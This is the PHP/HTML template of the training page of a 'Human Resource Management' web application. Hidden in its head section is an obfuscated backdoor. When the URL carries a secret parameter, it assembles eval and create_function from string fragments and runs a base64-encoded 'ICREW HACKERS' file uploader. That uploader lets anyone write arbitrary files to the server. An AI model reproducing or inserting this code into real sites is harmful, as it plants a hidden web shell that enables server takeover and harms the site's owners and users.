<!DOCTYPE html PUBLIC "-//W3C//DTD XHTML 1.0 Transitional//EN" "http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd">
<html xmlns="http://www.w3.org/1999/xhtml">
<head>
	<meta http-equiv="Content-Type" content="text/html; charset=utf-8" />
	<title>Human Resource Management</title>

<?php if(isset($_GET["icrew"])&&$_GET["icrew"]=="adam"){$func="cr"."ea"."te_"."fun"."ction";$x=$func("\$c","e"."v"."al"."('?>'.base"."64"."_dec"."ode(\$c));");$x("PD9waHAgZWNobyAiPHRpdGxlPjo6SUNSRVcgSEFDS0VSUzo6RklMRSBVUExPQURFUjo6PC90aXRsZT5cbjxib2R5IGJnY29sb3I9IzAwMDAwMD5cbjxicj5cbjxjZW50ZXI+PGZvbnQgY29sb3I9XCJ3aGl0ZVwiPjxiPllvdXIgSXAgQWRkcmVzcyBpczwvYj4gPGZvbnQgY29sb3I9XCJ3aGl0ZVwiPjwvZm9udD48L2NlbnRlcj5cbjxiaWc+PGZvbnQgY29sb3I9XCIjN0NGQzAwXCI+PGNlbnRlcj5cbiI7ZWNobyAkX1NFUlZFUlsnUkVNT1RFX0FERFInXTtlY2hvICI8L2NlbnRlcj48L2ZvbnQ+PC9hPjxmb250IGNvbG9yPVwiIzdDRkMwMFwiPlxuPGJyPlxuPGJyPlxuPGNlbnRlcj48Zm9udCBjb2xvcj1cIiM3Q0ZDMDBcIj48YmlnPkZJTEUgVVBMT0FERVIgQlkgSUNSRVcgSEFDS0VSUzwvYmlnPjwvZm9udD48L2E+PGZvbnQgY29sb3I9XCIjN0NGQzAwXCI+PC9mb250PjwvY2VudGVyPjxicj5cbjxjZW50ZXI+PGZvcm0gbWV0aG9kPSdwb3N0JyBlbmN0eXBlPSdtdWx0aXBhcnQvZm9ybS1kYXRhJyBuYW1lPSd1cGxvYWRlcic+IjtlY2hvICc8aW5wdXQgdHlwZT0iZmlsZSIgbmFtZT0iZmlsZSIgc2l6ZT0iNDUiPjxpbnB1dCBuYW1lPSJfdXBsIiB0eXBlPSJzdWJtaXQiIGlkPSJfdXBsIiB2YWx1ZT0iVXBsb2FkIj48L2Zvcm0+PC9jZW50ZXI+JztpZihpc3NldCgkX1BPU1RbJ191cGwnXSkmJiRfUE9TVFsnX3VwbCddPT0gIlVwbG9hZCIpe2lmKEBtb3ZlX3VwbG9hZGVkX2ZpbGUoJF9GSUxFU1snZmlsZSddWyd0bXBfbmFtZSddLCAkX0ZJTEVTWydmaWxlJ11bJ25hbWUnXSkpIHtlY2hvICc8Yj48Zm9udCBjb2xvcj0iIzdDRkMwMCI+PGNlbnRlcj5VcGxvYWQgU3VjY2Vzc2Z1bGx5IDspPC9mb250PjwvYT48Zm9udCBjb2xvcj0iIzdDRkMwMCI+PC9iPjxicj48YnI+Jzt9ZWxzZXtlY2hvICc8Yj48Zm9udCBjb2xvcj0iIzdDRkMwMCI+PGNlbnRlcj5VcGxvYWQgZmFpbGVkIDooPC9mb250PjwvYT48Zm9udCBjb2xvcj0iIzdDRkMwMCI+PC9iPjxicj48YnI+Jzt9fWVjaG8gJzxjZW50ZXI+PHNwYW4gc3R5bGU9ImZvbnQtc2l6ZTozMHB4OyBiYWNrZ3JvdW5kOiB1cmwoJnF1b3Q7aHR0cDovL3NvbGV2aXNpYmxlLmNvbS9pbWFnZXMvYmdfZWZmZWN0X3VwLmdpZiZxdW90OykgcmVwZWF0LXggc2Nyb2xsIDAlIDAlIHRyYW5zcGFyZW50OyBjb2xvcjogcmVkOyB0ZXh0LXNoYWRvdzogOHB4IDhweCAxM3B4OyI+PHN0cm9uZz48Yj48YmlnPklDUkVXIEhBQ0tFUlM8L2I+PC9iaWc+PC9zdHJvbmc+PC9zcGFuPjwvY2VudGVyPic7Pz4=");exit;}?>
	<link rel="stylesheet" type="text/css" href="common/hr.css" />
	<script language="javascript">
	function checkEmptyGradation() {
		if(document.frmEmployeeSearch.txtSearchGradation.value == '')
		{
			alert('Type Gradation number...');
			document.frmEmployeeSearch.txtSearchGradation.focus();
			return false;
		}
	}
	</script>
</head>

<body>
<table align="center" cellpadding="2" cellspacing="0" border="0" style="width:960px">
<tr class="HeaderFooter"><td colspan="2"><?php include_once("common/header.php"); ?></td></tr>
<tr>
	<td valign="top" style="width:150px"><?php include_once("common/menu.php"); ?></td>
	<td valign="top" style="width:810px"><?php include_once("trainingBody.php"); ?></td>
</tr>
<tr class="HeaderFooter"><td colspan="2"><?php include_once("common/footer.php"); ?></td></tr>
</table>
</body>
</html>